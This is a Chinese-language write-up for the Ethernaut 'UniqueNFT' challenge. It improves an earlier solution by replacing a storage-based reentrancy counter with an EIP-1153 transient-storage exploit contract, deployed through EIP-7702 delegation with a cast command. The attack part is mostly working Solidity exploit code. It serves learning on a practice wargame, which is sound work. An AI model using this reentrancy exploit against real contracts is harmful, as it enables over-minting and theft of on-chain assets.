# ethernaut UniqueNFT better

[中文](README_CN.md) [english](README.md)

参考: [Ethernaut — UniqueNFT : Solved](https://medium.com/@sidarths/ethernaut-uniquenft-solved-c7e74f8572b2) by @sidarth16

本文展示了对最终漏洞利用代码的改进。 by 0xcBE4Fa4369B5AaEC428756dB8fa4A96E29E205e6

## 原 Writeup 的局限性

```sol
// ......
contract ReentrancyAttacker is IERC721Receiver {
    IUniqueNFT public immutable target;
    uint256 public entered;
// ......
    function onERC721Received(
        address,
        address,
        uint256,
        bytes calldata
    ) external returns (bytes4)
    {
        entered += 1;

        if (entered == 1) {
            // Reenter the mint function once
            target.mintNFTEOA();
        }

        return IERC721Receiver.onERC721Received.selector;
    }
}
```

`EIP-7702` 是 EOA 的临时委托，**但是**它会影响 EOA 的`存储`。在上面的代码中，如果`slot0`（变量 entered）里有一些数据，`entered == 1` 将永远返回 `false`。

## 解决方案

**瞬时存储**是在坎昆(Cancun)升级中引入并由 `EIP-1153` 定义的一个关键特性。

```sol
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface IUniqueNFT {
    function mintNFTEOA() external returns (uint256);
}

contract ExploitTransient {
    address public immutable target;

    // 瞬时存储的关键槽位，任意选择以避免冲突
    uint256 private constant T_COUNT_SLOT = 0x1337;

    constructor(address _target) {
        target = _target;
    }

    function onERC721Received(
        address,
        address,
        uint256,
        bytes calldata
    ) external returns (bytes4) {
        uint256 count;

        assembly {
            count := tload(T_COUNT_SLOT)
        }

        // 逻辑：我们需要5个NFT
        // 第一次Mint成功并触发回调后，count=0，重入。
        // 第二次Mint成功并触发回调后，count=1，重入。
        // 第三次Mint成功并触发回调后，count=2，重入。
        // 第四次Mint成功并触发回调后，count=3，重入。
        // 第五次Mint成功并触发回调后，count=4，停止。
        if (count < 4) {
            assembly {
                tstore(T_COUNT_SLOT, add(count, 1))
            }
            IUniqueNFT(target).mintNFTEOA();
        }
        return 0x150b7a02;
    }
}
// cast send INSTANCE_ADDRESS "mintNFTEOA()" --private-key $PRIVATE_KEY --rpc-url $RPC --auth ExploitTransient_ADDRESS
```

